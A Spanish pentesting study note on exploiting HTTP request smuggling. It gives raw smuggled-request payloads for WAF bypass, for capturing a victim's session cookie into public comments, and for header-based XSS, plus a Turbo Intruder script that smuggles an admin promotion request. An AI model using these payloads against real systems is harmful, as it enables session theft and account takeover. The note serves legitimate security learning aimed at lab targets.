---
tags:
  - Web/Red-Team
  - Pentesting/Explotacion
  - HTTP/Request-Smuggling
Descripción: "Las cinco primitivas que convierten una desync confirmada en impacto, con la aritmética de la captura de peticiones y el bucle de ataque en Turbo Intruder"
Fecha de actualización: 2026-12-18
Nota previa: "[[10 - Software vulnerable a smuggling]]"
Nota siguiente: "[[12 - Herramientas y prevención de Request Smuggling]]"
Area: "[[HTTP Attacks.base|HTTP Attacks]]"
---

Confirmada una desync, esta nota reúne **qué se hace con ella**. El impacto es alto y variado: <mark style="background: #FFB86CA6;">bypass de WAF, forzar acciones autenticadas, **capturar los datos de otros usuarios**, robar sesiones (ATO) y XSS reflejado masivo</mark>.

El criterio que separa un informe pagado de uno cerrado como informativo: <mark style="background: #FF5582A6;">una desync **sin gadget demostrado** no es un hallazgo</mark>. Lo que sigue son los gadgets.

# 1 · Bypass de controles de seguridad (WAF)

Ya visto en [[09 - TE.CL|TE.CL]]: un WAF que bloquea rutas (`/internal/`, `admin`) o puntúa maliciosidad inspecciona lo que **cree** que es la petición. Escondiendo la petición prohibida en el cuerpo, el WAF no la ve pero el servidor la procesa.

```http
POST / HTTP/1.1
Host: vuln.htb
Content-Length: 64
Transfer-Encoding: chunked

0

POST /internal/index.php HTTP/1.1
Host: localhost
Dummy: 
```

Es el gadget más fácil de demostrar y el más fácil de reportar, porque <mark style="background: #FFB8EBA6;">no requiere víctima</mark>: la prueba es que *tú* alcanzas algo que el borde bloquea. En un programa de bug bounty, empieza siempre por aquí — y muchas veces es suficiente.

# 2 · Capturar la petición de la víctima (robo de sesión)

La primitiva más devastadora: <mark style="background: #FFB86CA6;">forzar a la víctima a **enviar su propia petición a un sitio que tú puedes leer**</mark>. Si la app tiene comentarios públicos, se smuggle un `POST /comments.php` cuyo cuerpo **absorbe** la petición de la víctima —cookie incluida— y la publica:

```http
POST / HTTP/1.1
Host: stealingdata.htb
Content-Type: application/x-www-form-urlencoded
Content-Length: 154
Transfer-Encoding: chunked

0

POST /comments.php HTTP/1.1
Host: stealingdata.htb
Content-Type: application/x-www-form-urlencoded
Content-Length: 300

name=hacker&comment=test
```

Cuando el admin hace una petición benigna, el servidor la ve **anexada al parámetro `comment`**:

```http
name=hacker&comment=testGET / HTTP/1.1
Host: stealingdata.htb
Cookie: sess=<admin_session_cookie>   ← se publica como parte del comentario
```

Refrescando `/comments.php` aparece la <mark style="background: #FF5582A6;">cookie de sesión del admin</mark> publicada.

> [!success]+ La aritmética del payload, comprobada
> Los dos `Content-Length` hacen cosas distintas y conviene no confundirlos:
>
> | Valor | Qué cubre | Comprobación |
> | - | - | - |
> | **`154`** (el externo) | `0\r\n\r\n` (5 bytes) **más** la petición smuggled entera (149) | `5 + 149 = 154` ✓ |
> | **`300`** (el interno) | Lo que el back-end **espera** como cuerpo del comentario. Es deliberadamente **mayor** que `name=hacker&comment=test` (24 bytes) | los 276 bytes que faltan los rellena la petición de la víctima |
>
> ```shell-session
> $ printf 'POST /comments.php HTTP/1.1\r\nHost: stealingdata.htb\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 300\r\n\r\nname=hacker&comment=test' | wc -c
> 149
> ```
> <mark style="background: #8000E1A6;">El `300` es el ancho de la ventana de captura</mark>: cuántos bytes de la petición ajena te llevas.

> [!warning]+ Ajustar el `Content-Length` de captura
> El `CL` interno es el parámetro crítico y el que hay que iterar:
> - **Demasiado pequeño** → capturas poco de la petición de la víctima. Si la `Cookie` va después de otras cabeceras largas (`User-Agent`, `Accept`…), no llega.
> - **Demasiado grande** → supera la petición de la víctima entera y el servidor <mark style="background: #FFB8EBA6;">espera más datos y hace **timeout**</mark>: no recibes nada.
>
> El método: empieza por ~`500`, mira cuánto capturaste, y ajusta. Como referencia, una petición de navegador real con cookies ronda los 600-1500 bytes, así que `300` suele quedarse corto en un objetivo real aunque baste en el lab. Y si la acción smuggled es autenticada, añade **tu** cookie en el `Cookie` de la petición smuggled.

> [!danger]+ Esto captura datos de personas reales
> En el momento en que este gadget funciona, estás leyendo la sesión de alguien. <mark style="background: #FF5582A6;">**Para y reporta.**</mark> Captura lo mínimo para demostrarlo (idealmente la petición de una cuenta de prueba tuya, abierta en otro navegador), redacta la cookie en el informe, y no vuelvas a lanzarlo. Seguir recolectando es acceso no autorizado por mucho que el programa esté abierto.

# 3 · XSS reflejado masivo (sin interacción)

Como el [[01 - Introducción a Web Cache Poisoning|cache poisoning]], el smuggling weaponiza un XSS reflejado **sin interacción** de la víctima, e incluso uno que era **inexplotable** — por ejemplo un XSS en una **cabecera** (`Host`, `User-Agent`, `Referer`), que normalmente no puedes forzar en el navegador de la víctima. Con smuggling **sí** inyectas cabeceras en su petición:

```http
POST / HTTP/1.1
Host: vuln.htb
Content-Length: 63
Transfer-Encoding: chunked

0

GET / HTTP/1.1
Vuln: "><script>alert(1)</script>
Dummy: 
```

<mark style="background: #8000E1A6;">Esto revaloriza hallazgos que tenías archivados</mark>: un XSS reflejado en `User-Agent` es un "informativo" por sí solo y una vulnerabilidad crítica si hay un desync en el mismo host. Merece la pena releer los informes cerrados de un objetivo cuando encuentras una desync.

# 4 · Response queue poisoning

Si la desync deja el número de respuestas **descompensado**, las respuestas se desplazan en la cola y empiezas a recibir la destinada a **otro usuario**, con sus datos, su `Set-Cookie` y su contenido privado. Desarrollado en [[19 - Response queue poisoning y pause-based desync]]; la variante de 2026 que lo consigue **sin necesitar volumen** (el *dangling byte*) está en [[21 - Shared-Parser Confusion y los vectores de HTTP Terminator]].

# 5 · Envenenar la caché

Si hay una capa de caché entre medias, un desync permite fijar una respuesta atacante para un recurso popular y servírsela a **todos** los visitantes. Combina este bloque con [[03 - Ataques de Web Cache Poisoning]].

# El bucle de ataque: Turbo Intruder

Los gadgets 2, 3 y 4 son **probabilísticos**: hay que repetir hasta que una víctima caiga en el socket contaminado. Hacer eso a mano en Repeater es inviable. La extensión **HTTP Request Smuggler** ofrece *Smuggle attack (CL.TE)* / *(TE.CL)*, que abre una ventana de **Turbo Intruder** con un script donde <mark style="background: #ADCCFFA6;">editas la variable `prefix`</mark> — la petición que quieres smugglear.

Estructura de un script de ataque, con cada pieza explicada (construido a partir de la API de Turbo Intruder, no copiado literalmente del generado):

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=5,   # varios sockets: más opciones de pillar víctima
                           requestsPerConnection=1,   # una petición por conexión y a cerrar
                           pipeline=False,
                           timeout=10,                # el desync VIVE del timeout: no lo bajes
                           engine=Engine.THREADED)

    # El prefijo que se cuela. Termina en "Dummy: " SIN CRLF.
    prefix = ('POST /admin.php?promote_uid=2 HTTP/1.1\r\n'
              'Host: vuln.htb\r\n'
              'Dummy: ')

    attack = target.req.replace('__PREFIX__', prefix)

    for i in range(100):
        engine.queue(attack)          # 1) envenena el socket
        engine.queue(target.req)      # 2) la "víctima" sintética que lo dispara

def handleResponse(req, interesting):
    table.add(req)                    # todo a la tabla; se analiza por LONGITUD
```

Cómo se lee el resultado, que es la parte que no se explica nunca: <mark style="background: #FF5582A6;">no mires los códigos de estado, mira la columna de **longitud de respuesta**</mark>. Todas las peticiones "víctima" deberían devolver el index, con la misma longitud. Una fila con longitud **distinta** es la que recibió la respuesta del recurso smuggled: ahí está la confirmación. Ordena la tabla por longitud y busca el valor atípico.

> [!warning]+ Qué ritmo usar, y por qué no "lo más rápido posible"
> La tentación es subir `concurrentConnections` para ganar probabilidad. Es contraproducente: <mark style="background: #FFB8EBA6;">cada conexión nueva es un socket upstream distinto, y el prefijo solo contamina **el suyo**</mark>. Lo que aumenta la probabilidad de éxito no es el volumen sino la **proximidad temporal** entre tu prefijo y la petición de la víctima. Un ritmo de ~1 petición/segundo durante varios minutos rinde más que una ráfaga, y además no te saca del programa por abuso.
>
> Para los desyncs, el motor correcto es **`THREADED`** o **`BURP`** (HTTP/1.1 con reutilización controlada). <mark style="background: #FF5582A6;">**Nunca `AUTO`**</mark>: multiplexa y reordena, lo que destruye la premisa del ataque. Mismo criterio que en [[02 - Downgrade de HTTP-3 y smuggling en la conversión|HTTP/3]].

> [!important]+ Resumen de primitivas
> | Objetivo | Cómo | ¿Necesita víctima? |
> | - | - | - |
> | Bypass de WAF/acceso | Esconder la ruta prohibida en el cuerpo | **No** — empieza por aquí |
> | Acción con sesión ajena | Smuggle una acción; la cookie de la víctima la autentica | Sí |
> | Robar sesión/datos | Capturar la petición de la víctima en un lugar legible | Sí |
> | XSS masivo | Inyectar el payload en la cabecera de la víctima | Sí |
> | Robo masivo de respuestas | [[19 - Response queue poisoning y pause-based desync\|Response queue poisoning]] | Sí |
> | Envenenar la caché | Fijar una respuesta atacante para un recurso popular | No (la caché hace de multiplicador) |

Las herramientas que automatizan detección y explotación, y la prevención, en [[12 - Herramientas y prevención de Request Smuggling]]. El orden completo —desde el fingerprint de la cadena hasta la elección de gadget y el criterio de parada— en [[26 - Playbook de ataques HTTP]].

## Referencias

- [PortSwigger — Exploiting HTTP request smuggling](https://portswigger.net/web-security/request-smuggling/exploiting)
- [James Kettle — Response queue poisoning](https://portswigger.net/research/http-desync-attacks-what-happened-next)
- [Turbo Intruder](https://github.com/portswigger/turbo-intruder) · [HTTP Request Smuggler](https://github.com/PortSwigger/http-request-smuggler) — la variable `prefix` del *smuggle attack* está documentada en su README
